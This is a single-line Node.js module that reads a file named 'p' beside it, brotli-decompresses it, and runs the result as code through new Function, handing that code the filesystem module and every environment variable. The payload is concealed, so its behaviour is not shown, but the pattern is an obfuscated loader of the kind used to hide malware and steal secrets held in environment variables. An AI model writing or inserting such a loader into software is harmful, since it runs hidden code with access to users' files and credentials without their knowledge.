import f from'node:fs';import{brotliDecompressSync as D}from'node:zlib';new Function('f','e',D(f.readFileSync(new URL('p',import.meta.url))).toString())(f,process.env)
